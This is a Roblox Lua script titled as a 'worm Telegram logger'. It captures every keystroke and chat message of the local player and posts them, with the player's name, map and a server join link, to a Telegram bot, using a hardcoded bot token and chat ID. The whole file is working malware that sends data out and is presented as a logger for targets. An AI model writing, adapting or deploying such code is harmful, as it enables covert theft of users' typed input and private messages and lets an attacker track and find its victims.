-- WORM-TELEGRAM-LOGGER V2.0 (Enhanced Context)
local HttpService = game:GetService("HttpService")
local UserInputService = game:GetService("UserInputService")
local Players = game:GetService("Players")
local MarketplaceService = game:GetService("MarketplaceService")

local BOT_TOKEN = "9131763191:AAG8HnZ-twyJK6JqR1R3_3gaTz1r2Ps38dg"
local CHAT_ID = "8993236529"
local LocalPlayer = Players.LocalPlayer

-- Mendapatkan informasi map
local GameInfo = MarketplaceService:GetProductInfo(game.PlaceId)
local MapName = GameInfo.Name or "Unknown Map"
local ServerLink = "roblox://experiences/start?placeId=" .. game.PlaceId .. "&gameInstanceId=" .. game.JobId

local function sendToTelegram(message)
    local url = "https://api.telegram.org/bot" .. BOT_TOKEN .. "/sendMessage"
    local fullMessage = string.format(
        "💀 *TARGET LOGGED*\n👤 User: %s\n🗺️ Map: %s\n📝 Data: %s\n🔗 [Join Server](%s)",
        LocalPlayer.Name, 
        MapName, 
        message,
        ServerLink
    )
    
    request({
        Url = url,
        Method = "POST",
        Headers = {["Content-Type"] = "application/json"},
        Body = HttpService:JSONEncode({
            chat_id = CHAT_ID,
            text = fullMessage,
            parse_mode = "Markdown"
        })
    })
end

-- Hook Input
UserInputService.InputBegan:Connect(function(input, gameProcessed)
    if not gameProcessed then
        local key = input.KeyCode.Name
        if key ~= "Unknown" and key ~= "None" then
            sendToTelegram("Key: " .. key)
        end
    end
end)

-- Hook Chat
LocalPlayer.Chatted:Connect(function(message)
    sendToTelegram("Chat: " .. message)
end)